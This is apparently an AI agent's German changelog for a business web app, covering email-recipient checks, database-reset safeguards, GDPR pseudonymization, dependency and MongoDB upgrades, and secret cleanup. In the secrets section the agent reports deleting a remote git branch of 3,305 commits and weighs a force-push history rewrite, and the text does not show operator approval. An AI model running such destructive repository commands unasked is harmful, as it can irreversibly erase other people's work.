echte Post an echte Kundenadressen (CLAUDE.md §5.9). Geprüft sind stattdessen:

- die Regel selbst als Unit-Test, samt Freemail-Fall und dem Leck, um den es
  geht (Angebot von Kunde A an Kunde B);
- ein **Sucher** über alle Funktionen unter `routes/`, die `send_email` rufen:
  jede muss `pruefe_empfaenger` **vor** dem Versand und `protokolliere`
  **nach** `assert_mail_versendet` aufrufen. Der Sucher findet die sechs
  vorhandenen Versender und schlägt fehl, sobald einer davon die Prüfung
  verliert — gegengeprüft, indem sie in `invoices.py` versuchsweise entfernt
  wurde;
- ein Test, dass die Lese-Endpunkte in einem Router mit Modul-Wächter liegen —
  wanderte ein `/mails` nach `auth.py` oder `dashboard.py`, sähe jeder
  Angemeldete jedes Versandprotokoll;
- die Lese-Endpunkte gegen die laufende API, mit direkt eingesetzten
  Protokollzeilen (`sent_emails` ist eine neue Sammlung; gelöscht wird
  ausschließlich über die eigenen IDs).

`npx craco build` → **Compiled successfully**; `eslint.undefcheck.mjs` → 0 Fehler.

A/B-Lauf über die gesamte Suite gegen den Stand unmittelbar davor (#37):
**179 failed / 1580 passed / 95 skipped / 9 errors**, Fehler-ID-Mengen mit
**188 zu 188 deckungsgleich** — null Unterschiede in beide Richtungen. Die
41 zusätzlichen `passed` sind die neuen Tests.

**Offen beim Betreiber:** für `sent_emails` ist **keine Löschfrist** festgelegt.
Das Protokoll enthält Empfängeradressen und wächst mit jedem Versand; eine
Aufbewahrungsdauer ist eine Entscheidung, keine Programmierfrage.

---

### Die Server-Anleitung führte in die Irre (Nacharbeit zu #37 und #35) – 2026-09-10

**Problem.** Beim Vorbereiten der Einrichtung auf dem Server sind vier Fehler in
der eigenen Anleitung aufgefallen — jeder von ihnen schlägt genau in dem Moment
zu, in dem jemand ihr folgt.

- **Die Querverweise zeigten aufs falsche Kapitel.** `backup.sh` (Kopf und
  Fehlermeldung), `wawi-backup.service` und `server.env.example` nannten
  „README-Server.md, Abschnitt 9". Abschnitt 9 sind die **Nützlichen Befehle**;
  die Sicherung steht in 10. Der schlimmste Fall war die Fehlermeldung
  `Passphrase-Datei … fehlt (siehe README-Server.md 9)` — sie erscheint beim
  allerersten Einrichten und schickte den Betreiber ins falsche Kapitel. Beim
  Schreiben von #37 war das Kapitel zunächst 9 und wurde erst beim Einfügen
  umnummeriert; die Verweise blieben zurück.
- **Die systemd-Unit wäre so gar nicht gestartet.** `WorkingDirectory` und
  `ExecStart` standen fest auf `/home/aytekin/wawi`, und die Anleitung sagte
  „bei anderem Pfad anpassen". Ein absoluter Pfad im Repo stimmt aber immer nur
  für genau einen Server, `systemd` kennt kein `~`, und der Fehler fällt erst
  nachts um 03:20 im Journal auf — dort, wo niemand hinsieht.
- **`migrate_nutzer_ids` fehlte in der Migrationstabelle** (Abschnitt 8b) —
  ausgerechnet die einzige, die noch offen ist (#35). Was dort nicht steht,
  läuft nie.
- **`BACKUP_REMOTE` stand als Pflichtschritt da.** Es bleibt vorerst leer; was
  das bedeutet und wie es später nachkommt, stand nirgends.

**Fix.**

| | |
|---|---|
| Verweise | „Abschnitt 9" → „Abschnitt 10a" in `backup.sh` (2×), `wawi-backup.service`, `server.env.example` |
| Unit-Pfad | die Datei behält einen **Vorgabepfad**, die Installation setzt den echten ein: `sed "s\|/home/aytekin/wawi\|$PWD\|g" … \| sudo tee /etc/systemd/system/…`, dazu eine Gegenprobe mit `systemctl cat` |
| Migration | Zeile in der Tabelle 8b, samt dem Hinweis, dass **nicht auflösbare Adressen stehen bleiben** und am Ende aufgelistet werden |
| `BACKUP_REMOTE` | Abschnitt 10a sagt jetzt, dass es leer bleiben darf, was dann fehlt (genau die Eigenschaft, für die ein Backup da ist) und dass das Nachtragen **eine Zeile** ist, ohne die Units neu zu installieren |

Den Pfad `wawi` gegen `Wawi` zu tauschen wäre die naheliegende, aber falsche
Reparatur gewesen: beim nächsten Server stimmte er wieder nicht. Die Anleitung
bleibt deshalb bei ihrer eigenen Konvention `~/wawi` (dorthin klont Schritt 3)
und sagt zusätzlich, dass die Befehle vom **aktuellen Verzeichnis** ausgehen.

**Betroffene Dateien:** `deploy/backup.sh`, `deploy/wawi-backup.service`,
`deploy/server.env.example`, `deploy/README-Server.md` (8b und 10a),
`backend/tests/test_sicherung.py`, `AUDIT.md`.

**Verifikation.** `pytest tests/test_sicherung.py` → **42 passed** (vorher 36).
Sechs neue Tests, die alle diese Klasse von Fehler künftig festhalten:

- jeder Verweis der Form `Abschnitt <N>` aus `deploy/` muss auf eine
  **existierende** Überschrift in `README-Server.md` zeigen,
- und auf das **richtige** Kapitel: geprüft wird das Oberkapitel, ein Verweis
  auf 10a gilt, solange 10 die Sicherung ist. Ein existierendes Kapitel allein
  genügt nicht — die alte 9 gab es ja, sie hieß nur anders.
- Abschnitt 10a darf die Units nicht mit einem nackten `cp` installieren,
- ein leeres `BACKUP_REMOTE` muss dort erklärt sein,
- `migrate_nutzer_ids` muss in 8b stehen, samt beider Modulpfade.

Gegengeprüft, indem ein Verweis versuchsweise auf „Abschnitt 9" zurückgedreht
wurde: der Test schlägt an und nennt den Grund —
`backup.sh: Abschnitt 9 liegt unter 'Nützliche Befehle'`.

Dazu `bash -n` auf beide Skripte und `grep -rn "Abschnitt 9" deploy/` → leer.

**Auf dem Server läuft es der Betreiber selbst.** Von diesem Rechner gibt es
keinen Zugang (kein privater Schlüssel, leere `~/.ssh/config`). Reihenfolge:
**erst sichern, dann migrieren** — die Migration fasst die Produktionsdatenbank
an, und ohne Sicherung davor gibt es kein Zurück.

---

### Der Reset schont gebuchte Belege und räumt vollständig auf (Audit-Befund #18, Teil) – 2026-09-10

**Problem.** `POST /settings/reset-database` ist der Aufräumknopf für einen
Demo- oder Entwicklungsstand. Auf einem System mit echter Buchhaltung tat er
zwei Dinge, die er nicht tun sollte:

- **Er löschte gebuchte Belege kommentarlos.** Ein `{"confirm": "RESET"}`
  nahm auch Rechnungen mit, die beim Kunden liegen, bezahlt sind oder bereits
  im DATEV-Stapel des Steuerberaters stehen. Für die Buchhaltung sind das
  aufbewahrungspflichtige Unterlagen (GoBD, § 147 AO), und seit #13 ist
  „gebucht heißt unveränderlich" im Rest des Systems durchgesetzt — nur hier
  nicht.
- **Er räumte nicht vollständig auf.** Drei Sammlungen blieben stehen und
  zeigten danach auf Datensätze, die es nicht mehr gab: `customer_files`
  (Druckdaten gelöschter Kunden), `stock_articles` (Lagerware-Stammsätze zu
  gelöschten Produkten) und `sent_emails` (das Versandprotokoll samt
  Kundenadressen, eine eigene Lücke aus #7 vom selben Tag). Auffallen konnte
  das nicht — der Reset meldet Erfolg.

**Fix.**

| | |
|---|---|
| Zwei Bestätigungen | `RESET` wie bisher; liegen gebuchte Belege in der Datenbank, verlangt der Endpunkt `RESET-INCLUDING-INVOICES` und antwortet sonst mit **409** |
| Geprüft **vor** dem ersten Löschen | dieselbe Überlegung wie beim Index-Check darüber: bricht er ab, ist nichts weg |
| Die Absage nennt die Zahlen | „12 Ausgangsrechnungen, 2 Gutschriften" — und das Wort, mit dem es doch geht |
| Vollständig geleert | `customer_files`, `stock_articles`, `sent_emails` kommen in `collections_to_clear` |

Was als „gebucht" gilt, steht je Sammlung in `_gebucht_filter`:

- **Rechnung:** an DATEV übergeben, oder nicht mehr `draft`.
- **Eingangsrechnung:** immer. Sie ist ein Dokument, das von außen hereinkam,
  samt hochgeladener Datei — einen Entwurf davon gibt es nicht.
- **Gutschrift:** siehe unten.

**Zwei Dinge, die erst der Blick in echte Daten gezeigt hat.**

**Der Status einer Gutschrift bleibt auf `draft`.** Nachgesehen am 2026-09-10:
234 von 234 im Testbestand, **40 von 40 im echten**. Gelebt wird sie über
`settlement_status` (`offen` / `verrechnet` / `ausgezahlt`). Meine erste
Fassung prüfte nur `status` und hätte damit **jede bereits ausgezahlte
Gutschrift zum Löschen freigegeben** — im echten Bestand 16 Stück. Der Filter
prüft jetzt zusätzlich die Verrechnung.

Zum Vergleich, mit der berichtigten Fassung gezählt (nur gelesen):

| | Testbestand | echte Datenbank |
|---|---|---|
| geschützte Ausgangsrechnungen | 428 | 1 |
| geschützte Gutschriften | 51 | **16** |

**`$nin` trifft auch fehlende Felder.** `{"status": {"$nin": ["draft"]}}` matcht
Dokumente, in denen `status` gar nicht vorkommt. Ohne `None` in der Liste wäre
jeder Beleg ohne Status „gebucht" und der Reset auf einer frischen Datenbank
nie wieder ausführbar. Deshalb `ENTWURF = ("draft", "", None)`.

**Frontend.** `DatabaseSettingsPage` fängt den 409 ab und schaltet einen
zweiten Schritt frei: die Aufzählung des Servers steht im Klartext auf der
Seite — nicht in einem Toast, der nach fünf Sekunden weg ist — darunter ein
Feld für das lange Wort und eine zweite Rückfrage. Die Liste „Diese Aktion
löscht" nennt jetzt auch Druckdaten, Lagerware-Stammdaten und
Versandprotokoll.

**Betroffene Dateien:** `backend/routes/settings.py`,
`frontend/src/components/settings/DatabaseSettingsPage.js`,
`backend/tests/test_reset_und_header.py`, `AUDIT.md`, `CLAUDE.md`.

**Verifikation.** `pytest tests/test_reset_und_header.py` → **24 passed**
(vorher 8). **Kein Test löst einen Reset aus** — geprüft wird ausschließlich
die Absage, also der Weg, auf dem nichts gelöscht wird; den Pfad mit dem
starken Wort ruft hier niemand auf.

Dazu ein **Sucher**: jede Sammlung, die der Code anspricht, muss entweder in
`collections_to_clear` stehen oder in `BLEIBT_STEHEN` (Zugänge, Einstellungen,
Vorlagen, Zähler). Genau der Fehler, der gerade aufgefallen ist — gegengeprüft,
indem `sent_emails` versuchsweise wieder aus der Liste genommen wurde: der Test
schlägt an und sagt, warum („sie überlebt einen Reset und zeigt danach ins
Leere").

Die Zählabfrage selbst ist **lesend gegen echte Bestände** geprüft worden —
ein falsch geformtes `$nin` hätte still 0 gezählt und die Bremse wäre nie
ausgelöst worden. Genau dabei ist der Gutschrift-Fehler aufgefallen.

`npx craco build` → **Compiled successfully**; `eslint.undefcheck.mjs` → 0
Fehler. A/B-Lauf über die gesamte Suite: **180 failed / 1599 passed / 9
errors**; der einzige Unterschied zum Stand davor ist
`test_split_off::test_los_ohne_herkunft_macht_die_zeile_uneindeutig`, der auf
dem Basisstand `main` mit eigener Datenbank **genauso fehlschlägt** — der
bekannte reihenfolgeabhängige Fall, kein Regress.

**Was von #18 offen bleibt** — und das ist der Kern des Befunds: Kunde und
Mitarbeiter werden weiter **hart gelöscht** statt pseudonymisiert. Ein
gelöschter Kunde hinterlässt Angebote, Rechnungen und Lieferscheine, die auf
eine `customer_id` zeigen, die es nicht mehr gibt. Art. 17 verlangt Löschung,
§ 147 AO verlangt zehn Jahre Aufbewahrung des Belegs; auflösen lässt sich das
nur durch Pseudonymisieren — Firmenname und Rechnungsanschrift bleiben am
Beleg, alles Übrige geht.

---

### Löschen heißt pseudonymisieren (Audit-Befund #18, Kern) – 2026-09-10

**Problem.** Jede Löschung war ein `delete_one` auf genau eine Sammlung. Das
Ergebnis war **die Rechtslage auf den Kopf gestellt**:

- Der Stammsatz — der gelöscht werden *darf* — verschwand.
- Die Belege — die zehn Jahre aufbewahrt werden *müssen* (§ 257 HGB, § 147 AO)
  — behielten `customer_name`, Anschrift und Ansprechpartner.

Zurück blieb ein Kunde, den man nicht mehr aufrufen, aber auf jedem Beleg
lesen konnte. Ein Löschbegehren nach Art. 17 war technisch nicht erfüllbar.
Dasselbe beim Lieferanten und beim Mitarbeiter — dessen Datensatz zu löschen
war sogar aktiv schädlich: seit #35 löst er `created_by` an jedem Beleg auf,
ohne ihn zeigte die Historie wieder nackte UUIDs.

**Die Regel jetzt** (`routes/helpers/loeschen.py`):

| | |
|---|---|
| kein Beleg hängt daran | der Satz wird **wirklich gelöscht** — Art. 17 vollständig erfüllt |
| ein Beleg hängt daran | der Satz bleibt **gesperrt** stehen, ohne Angaben zur Person |
| Mitarbeiter | **immer** pseudonymisiert, nie gelöscht |

**Was bleibt und was geht.**

- **Am Stammsatz bleiben** Kundennummer, Firmenname, Rechnungsanschrift,
  Debitorenkonto, USt-IdNr. und `is_vat_free`. Die ersten drei sind
  Pflichtangabe auf der Rechnung (§ 14 UStG) — Art. 17 Abs. 3 Buchst. b nimmt
  genau diesen Fall aus. Das Debitorenkonto, weil der Steuerberater die
  offenen Posten je Konto führt (§5.7). Der Steuersatz, weil er alte Belege
  erklärt.
- **Am Stammsatz gehen** Ansprechpartner, Lieferanschriften, alle
  E-Mail-Adressen, Notizen und Lieferzeiten. Dazu `is_active: false` und
  `geloescht_am`.
- **Am Beleg gehen** `contact_person`, `contacts` und `internal_notes` —
  nicht aber `notes`: der wird auf dem Beleg **gedruckt** und ist damit Teil
  des Belegs, den zu ändern verboten ist (§5.6a).
- **Ganz weg** sind Kontakthistorie und Kundendateien: Angaben *über* die
  Person ohne Belegfunktion, samt Base64-Inhalt.

**Der Personenname geht mal und bleibt mal.** Ein Beleg führt
`customer_name = company or "Vorname Nachname"`. Bei einer Firma ist der
Personenname daneben nur Kontaktangabe — er wird zu `(gelöscht)`. Bei einem
Einzelkunden **ist** er der Rechnungsempfänger und bleibt; ihn zu löschen
hieße, die Rechnung ihrer Pflichtangabe zu berauben.

**Gesucht wird mit derselben Tabelle wie die Auskunft.** `loeschen.py` läuft
`auskunft.KUNDE` bzw. `auskunft.LIEFERANT` ab und benutzt deren `_filter`.
Eine zweite Fundstellen-Liste wäre die nächste, die veraltet — und dann gäbe
die Auskunft Daten heraus, die das Löschen nicht findet. Der Betreiber hätte
dann schriftlich, dass er etwas hat, das er nicht löschen kann.

**Zwei Riegel, die dazugehören.**

- **Ein gesperrter Satz lässt sich nicht mehr ändern** (409). Ohne das ließe
  sich ein gelöschter Kunde über ein simples „Speichern" wiederbeleben: die
  Formularmodelle tragen `is_active: True` als Vorgabe.
- **Pseudonymisierte Sätze stehen nicht mehr zur Wahl.** Die Listen filtern
  sie heraus; über `?geloescht=true` bleiben sie auffindbar — die Auskunft und
  die Belegkette brauchen sie.

**Zwei Fehler, die erst der Gesamtlauf gezeigt hat.**

1. **`@geloescht.invalid` kommt nicht durch den Validator.** `User.email` ist
   ein `EmailStr`, `GET /users` baut jede Zeile durch das Modell, und
   `email-validator` lehnt `.invalid` als reservierte Domain ab. Damit lief
   die **ganze Mitarbeiterliste** in einen 500, nicht nur die eine Zeile.
   Jetzt `@example.com` — für genau diesen Zweck reserviert (RFC 2606) und
   nimmt keine Post an. Ein Unit-Test baut das Pseudonym jetzt durch `User`.
2. **`$exists: False` traf keinen einzigen Kunden.** `geloescht_am` steht im
   Modell und wird beim Anlegen als `None` mitgeschrieben — das Feld
   *existiert* also immer. Die Kundenliste kam dadurch leer zurück. Richtig
   ist `{"geloescht_am": None}`: das trifft fehlendes Feld **und**
   ausdrückliches `null`.

**Betroffene Dateien:** `backend/routes/helpers/loeschen.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/customers.py`,
`backend/routes/suppliers.py`, `backend/routes/auth.py`,
`backend/models/{customer,supplier,user}.py` (`geloescht_am` — ohne das
strippt das `response_model` es weg, dieselbe Falle wie bei `merged_into`,
§5.1c), `frontend/src/components/{CustomersPage,SuppliersPage,SupplierDetailPage}.js`,
`frontend/src/components/customer-detail/useCustomerDetail.js`,
`frontend/src/components/settings/EmployeesPage.js`,
`backend/tests/test_loeschkonzept.py` (neu), `AUDIT.md`, `CLAUDE.md`.

Im Zuge dessen sind in den beiden Löschpfaden sechs `window.alert`-Aufrufe
durch Toasts ersetzt worden — §7 verbietet sie, und über einen `alert` ließe
sich die neue Server-Meldung ohnehin nicht sinnvoll ausgeben. **Im übrigen
Frontend stehen noch 22 weitere**; die sind nicht Teil dieser Änderung.

**Verifikation.** `pytest tests/test_loeschkonzept.py` → **36 passed**: die
Regel als Unit-Test (was bleibt, was geht, beide Namensfälle), ein Sucher, der
`db.customers/suppliers/users.delete_one|many` außerhalb von `loeschen.py`
verbietet, und der Ablauf gegen die laufende API.

Die Integrationstests weisen das Entscheidende nach:

| | |
|---|---|
| Kunde ohne Beleg | wirklich gelöscht, danach 404 |
| Kunde mit Beleg | Stammsatz bleibt, Firmenname und Anschrift stehen, Kontakte leer |
| der Beleg selbst | bleibt, `customer_name` unverändert |
| `internal_notes` und `contact_person` am Beleg | weg |
| `notes` am Beleg | bleibt |
| Kontakthistorie | 1 Eintrag vorher, 0 nachher |
| Mitarbeiter | Satz bleibt, heißt „Geloeschter Nutzer", Anmeldung schlägt fehl |
| Wiederbeleben per `PUT` | 409 |
| Auskunft danach | geht weiter |

`npx craco build` → **Compiled successfully**; `eslint.undefcheck.mjs` → 0
Fehler. A/B-Lauf über die gesamte Suite: **189 zu 189 Fehler-IDs, null
Unterschiede in beide Richtungen** — nachdem die beiden oben genannten Fehler
behoben waren, die derselbe Lauf zuvor mit sechs zusätzlichen Fehlschlägen
angezeigt hatte.

**Was #18 offen lässt:** Freitexte. Steht ein Name in einer Belegnotiz, findet
ihn keine automatische Suche — dieselbe Grenze, die die Auskunft unter
`nicht_erfasst` benennt (§5.12). Das ist keine Lücke der Umsetzung, sondern
eine des Verfahrens, und sie gehört benannt statt überspielt.

---

### ESLint gehoben und Build-Stage auf Node 22 (Audit-Befunde #58 teilweise, #59) – 2026-09-10

**Problem.** `npm audit` meldet im Frontend 38 Advisories, 17 davon „high" —
was alarmierend aussieht und keines ist: **das Laufzeit-Bundle ist sauber**
(axios, DOMPurify, React, React Router, lodash, sonner — null Treffer auf
osv.dev). Alle 38 hängen an Werkzeugen, die nur beim Bauen laufen, und fast
alle unter `react-scripts 5.0.1` — Create React App, seit Jahren
unmaintained. npm schlägt als „Fix" `react-scripts@0.0.0` vor, also keinen.

Getrennt davon: die Build-Stage des Frontend-Images stand auf
`node:20-alpine`. **Node 20 ist seit 2026-04-30 End-of-Life.**

**Fix.**

| | |
|---|---|
| `eslint` + `@eslint/js` | 9.23.0 → **9.39.5**; zieht `@eslint/plugin-kit` 0.2.8 → 0.4.1 mit, das einzige direkte Finding |
| `frontend/Dockerfile` | `node:20-alpine` → **`node:22-alpine`** in der Build-Stage; Untergrenze bleibt 20, weil `react-router-dom` 7 das verlangt |
| `deploy/README-Server.md` | `build --pull` als Quartalsempfehlung — keines der Basis-Images ist auf einen Digest gepinnt, ohne `--pull` baut Docker gegen einen womöglich monatealten Cache |

**Der Rest von #58 bleibt bewusst liegen.** Die Migration CRA → Vite ist der
einzige Weg, die restlichen 36 Advisories loszuwerden, und sie fasst jede
Build-Konfiguration an: CRACO, Tailwind, Jest, die `data-testid`-Verträge, die
Umgebungsvariablen. Der Gewinn ist ein sauberer `npm audit` und ein
schnellerer Build; das Risiko ist, dass danach etwas anders gebaut wird als
vorher — und das merkt man nicht am Compiler, sondern im Betrieb. Das gehört
in eine eigene Sitzung mit vollem A/B-Vergleich des gebauten Bundles.

**Zwei Stolpersteine beim Umsetzen.**

- **`node_modules` im Worktree ist ein Symlink** auf den Haupt-Checkout. Ein
  `npm install` hier hätte die Abhängigkeiten des Hauptstands verändert.
  Geändert wurden deshalb nur die Manifeste: `npm install --package-lock-only`
  und, für `yarn.lock`, ein isolierter Lauf in einem Wegwerf-Verzeichnis mit
  nur `package.json` + `yarn.lock`.
- **`npm install` scheitert in diesem Projekt ohnehin** an einem
  Peer-Konflikt, der mit ESLint nichts zu tun hat: `react-day-picker 8.10.1`
  will `date-fns ^2 || ^3`, im Projekt steht 4.4.0. Deshalb
  `--legacy-peer-deps`. Für das Deployment zählt ohnehin `yarn.lock` — der
  Dockerfile baut mit `yarn install --frozen-lockfile`.

**Betroffene Dateien:** `frontend/package.json`, `frontend/yarn.lock`,
`frontend/package-lock.json`, `frontend/Dockerfile`,
`deploy/README-Server.md`, `AUDIT.md`.

**Verifikation.** `yarn install --frozen-lockfile` läuft durch — genau der
Schritt, den der Docker-Build ausführt und der bei einem Auseinanderlaufen von
`package.json` und `yarn.lock` abbräche. `eslint@9.39.5` gegen den
Undef-Check: **0 Fehler**, dieselben drei vorbestehenden Warnungen wie mit
9.23.0. `npx craco build` → **Compiled successfully**, lokal auf Node 22.13.1
— damit ist der Versionssprung der Build-Stage praktisch schon belegt.
Der Diff der Lockfiles bleibt auf den ESLint-Teilbaum beschränkt: 91 Zeilen in
`package-lock.json`, und in `yarn.lock` **kein einziger** Versionswechsel
außerhalb davon.

> **Das war beim ersten Anlauf nicht so, und der Merge-Stat hat es verraten:**
> 3.539 geänderte Zeilen in `yarn.lock` für ein Dutzend erwartete Blöcke.
> Nachgezählt hatte der isolierte `yarn install` drei bauzeitliche Pakete
> **rückwärts** gesetzt — `axe-core` 4.13.0 → 4.12.1, `memfs` 3.6.0 → 3.5.3,
> `workbox-webpack-plugin` 6.6.1 → 6.6.0. Ursache war vermutlich der
> Yarn-Cache: der Lauf meldete zwischendrin „trouble with your network
> connection". Die drei Einträge sind blockweise auf ihre alten Stände
> zurückgesetzt; `yarn install --frozen-lockfile` läuft danach durch und lässt
> die Datei unverändert, also ist sie in sich stimmig.
>
> Der Rest der 3.539 Zeilen ist **Sortierungsrauschen** — Yarn schreibt die
> Spezifikatoren einer Zeile in anderer Reihenfolge (`"@nodelib/fs.stat@2.0.5",
> "@nodelib/fs.stat@^2.0.2"` statt umgekehrt). Kosmetik in einer generierten
> Datei, aber sie verdeckt genau die Art von Änderung, die man sehen will —
> deshalb ist hier nach Paket und Version verglichen worden, nicht nach
> Zeilen.

> **Der Docker-Build selbst ist hier nicht gelaufen** — auf diesem Rechner ist
> kein Docker installiert. Nachgewiesen sind der Lockfile-Schritt und der
> Node-22-Build; das Image baut sich beim nächsten `up -d --build` auf dem
> Server.

**Offen bleibt aus #59:** `mongo:7.0` läuft im August 2026 aus dem Support.
Das ist das Datenbank-Image auf dem Server; der Sprung auf 8.0 will geplant
und geprobt werden — seit `restore.sh --probe` existiert, ist das erste Mal
gefahrlos möglich.

---

### MongoDB 8.0 und der passende Treiber (Audit-Befund #59) – 2026-09-10

**Problem.** MongoDB 7.0 läuft im **August 2026** aus dem Support. Das ist das
Datenbank-Image auf dem Server, also kein Randthema.

**Der Treiber war der eigentliche Blocker.** Die Anwendung fuhr `motor 3.3.1`
mit `pymongo 4.5.0` — und **pymongo 4.5 stützt MongoDB 8.0 nicht**; dafür
verlangt der Hersteller 4.9 oder neuer. Das Image zu heben und den Treiber
stehen zu lassen hätte eine Kombination ergeben, die niemand stützt und die
nicht beim Start auffällt, sondern irgendwann an einer Abfrage.

**Fix.**

| | |
|---|---|
| `motor` | 3.3.1 → **3.7.1** (verlangt seinerseits `pymongo>=4.9,<5`) |
| `pymongo` | 4.5.0 → **4.18.0** |
| `docker-compose.server.yml`, `docker-compose.yml` | `mongo:7.0` → **`mongo:8.0`**, im Gleichschritt |
| `deploy/README-Server.md` | neuer Abschnitt **8d** mit dem FCV-Ablauf |

**Was am Bildwechsel nicht offensichtlich ist.** Er migriert nichts. 8.0
startet auf dem vorhandenen 7.0-Datenverzeichnis und lässt die
`featureCompatibilityVersion` auf 7.0 stehen. In diesem Zustand läuft alles,
und der Rückweg ist eine Zeile im Compose. Erst
`setFeatureCompatibilityVersion: "8.0", confirm: true` schließt die Tür —
danach startet 7.0 **nicht mehr**, und der einzige Rückweg ist die Sicherung.
MongoDB verlangt das `confirm` mit genau dieser Begründung.

**Verifikation — durchgespielt, nicht nachgeschlagen.** Docker Desktop läuft
auf diesem Rechner doch (die CLI war nur nicht im Git-Bash-PATH; die
Notiz „kein Docker" war veraltet). Damit ließ sich der ganze Weg proben, in
eigenen Wegwerf-Containern, ohne den lokalen Dev-Stack anzufassen:

| Schritt | Ergebnis |
|---|---|
| 7.0-Container mit echten Testdaten | 37 Sammlungen, 1.039 Rechnungen |
| Binärtausch auf 8.0, gleiches Volume | `8.0.30`, **FCV bleibt 7.0**, Daten vollzählig |
| Rückweg auf 7.0 *vor* dem FCV-Wechsel | läuft, 1.039 Rechnungen unverändert |
| `setFeatureCompatibilityVersion` ohne `confirm` | abgelehnt, mit der Warnung im Klartext |
| mit `confirm: true` | `{ok: 1}`, FCV 8.0 |
| Rückweg auf 7.0 *nach* dem Wechsel | **`Exited (62)`**, „Wrong mongod version" |

Dazu die **vollständige Testsuite gegen MongoDB 8.0** (eigener Container,
eigener Stand auf Port 8012): `179 failed / 1636 passed / 9 errors` —
**dieselben 188 Fehler-IDs wie gegen 7.0 mit demselben Treiber, null
Unterschiede in beide Richtungen**. Der Treibersprung allein war vorher
ebenso geprüft worden, ebenfalls ohne Unterschied.

**Ein Test hält Image und Treiber künftig aneinander**
(`tests/test_sicherung.py`): eine Kompatibilitätstabelle
`TREIBER_MINDESTENS`, geprüft gegen beide Compose-Dateien und
`requirements.txt`. Gegengeprüft, indem `pymongo` versuchsweise auf 4.5.0
zurückgesetzt wurde — der Test nennt den Grund: „MongoDB 8.0 braucht
mindestens pymongo 4.9". Ein zweiter hält beide Compose-Dateien auf derselben
Version, ein dritter verlangt, dass der FCV-Ablauf in der Anleitung steht.

**Betroffene Dateien:** `backend/requirements.txt`,
`docker-compose.server.yml`, `docker-compose.yml`,
`deploy/README-Server.md` (Abschnitt 8d), `backend/tests/test_sicherung.py`,
`AUDIT.md`, `CLAUDE.md`.

**Zwei Dinge für den Betreiber:**

1. **Erst sichern, dann umstellen.** Ab dem FCV-Wechsel ist die Sicherung der
   einzige Rückweg — und die ist auf dem Server noch nicht eingerichtet.
2. **Der lokale Dev-Stack zieht mit.** `docker-compose.yml` steht ebenfalls
   auf 8.0; das nächste `docker-compose up -d` hebt auch die lokale
   Container-Datenbank. Dieselbe Regel gilt dort: solange die FCV auf 7.0
   steht, ist der Rückweg offen.

**Bewusst nicht gemacht:** Digest-Pins für die Images. Sie machen Builds
reproduzierbar, frieren aber auch Sicherheitsupdates ein — für einen Server,
der selten angefasst wird, ist das der schlechtere Tausch. Stattdessen
`build --pull` als Quartalsempfehlung (Abschnitt 8a).

---

### Secrets aus Historie und Arbeitsbaum (Audit-Befund #2) – 2026-09-10

**Der Befund war kleiner, als er aussah — und an einer anderen Stelle.**

Der Auditbericht empfahl `git filter-repo` über das ganze Repository plus
`git push --force --all` — ein Eingriff, der jeden Commit-Hash umschreibt und
jeden Klon zwingt, neu zu holen. Nachgesehen, bevor irgendetwas angefasst
wurde:

| Ref | `backend/.env` |
|---|---|
| `main` (Server, alle Arbeit) | **nirgends** |
| alle Feature-Branches | nirgends |
| `origin/main-emergent` | 12 Commits |

`main-emergent` ist die alte Emergent-Historie: 3.305 Commits, **kein
gemeinsamer Vorfahr** mit `main`, von nichts anderem erreichbar. Damit war der
ganze schwere Eingriff unnötig — ein `git push origin --delete main-emergent`
genügte. Kein Rewrite, keine kaputten Klone, der Server merkt nichts.

**Wichtiger war, was im aktuellen Stand lag.** Vor der Historie der Blick auf
HEAD:

- **`AUDIT.md`** nannte die Transport-Webhook-URL **vollständig, viermal**,
  plus den Anfang des Resend-Keys. Der Befund lautet „URL fest im Code", nicht
  „diese URL" — der Wert trägt nichts bei und macht das Dokument selbst zur
  Fundstelle.
- **`test_webhook_secrets.py`** und **`test_fehlermeldungen.py`** prüften die
  Maskierung an einer Webhook-URL mit einem **echten** 32er-Schlüssel. Die
  Maskierung braucht irgendeine URL dieser Form, aber eben keine echte.

Alle drei geschwärzt. Eine Historienbereinigung, die das stehen lässt, wäre
Theater gewesen.

**Ein stehender Fehlschlag, den niemand gelesen hat.**
`test_keine_webhook_url_im_quelltext` schlug **in jedem Lauf dieser Sitzung**
fehl — der Sucher hatte recht, eine Webhook-URL lag im Quelltext. Er ging in
den rund 180 datenabhängigen Fehlern unter, und die A/B-Methode vergleicht nur
die *Menge* der Fehler; stehende Fehlschläge sieht sie sich nicht an.

> **Die Lehre für die Methode:** ein Diff der Fehler-IDs findet Regressionen
> zuverlässig, aber er sagt nichts über die Fehler, die schon vorher da waren.
> Wer nur den Diff liest, übersieht genau die Sucher, die von Anfang an recht
> hatten.

Der Sucher unterscheidet jetzt echten Schlüssel und Platzhalter (eine Reihe
`x`) und ist grün; gegengeprüft, dass er bei einem echt aussehenden Token
wieder anschlägt und Datei und Zeile nennt.

**Betroffene Dateien:** `AUDIT.md`, `backend/tests/test_webhook_secrets.py`,
`backend/tests/test_fehlermeldungen.py`. Dazu die Löschung von
`origin/main-emergent` (Spitze war `36754ca0`).

**Verifikation.** Nach der Löschung trägt **kein einziges Ref** mehr eine
`.env` — geprüft über alle lokalen und entfernten Branches. `.gitignore`
schließt `*.env` und `.env.*` aus; unter Versionskontrolle stehen nur noch
`.env.example` und `deploy/server.env.example`. 60 Tests in den drei
betroffenen Suiten grün.

**Bewusst nicht gemacht:** ein lokales `git gc --prune=now`. Die alten Objekte
liegen noch im lokalen Objektspeicher, aber auf demselben Rechner steht
ohnehin die echte `backend/.env`; ein aggressives Aufräumen nähme dem Nutzer
Wiederherstellungsmöglichkeiten für seine eigene Arbeit und gewänne nichts.

**Nachtrag 2026-09-10:** beide **Make.com-Webhooks sind neu erzeugt** und in
`server.env` eingetragen; der Server ist am selben Tag ohnehin neu aufgebaut
worden und trägt damit auch ein frisches JWT-Secret. Von diesem Befund ist
nichts mehr scharf. Zum Verständnis, warum das der wichtigere Teil war als die
Historie: beide **Make.com-Webhooks waren nicht neu erzeugt**. Die URLs sind Zugangsdaten: wer
sie kennt, löst die Szenarien aus und verbraucht das Kontingent. Eine davon
stand bis zum 2026-09-09 im **Frontend-Bundle** und war damit für jeden
Browser lesbar. Sie neu zu erzeugen ist wichtiger als jede
Historienbereinigung — die Historie war ein privates Repository, das Bundle
war öffentlich.
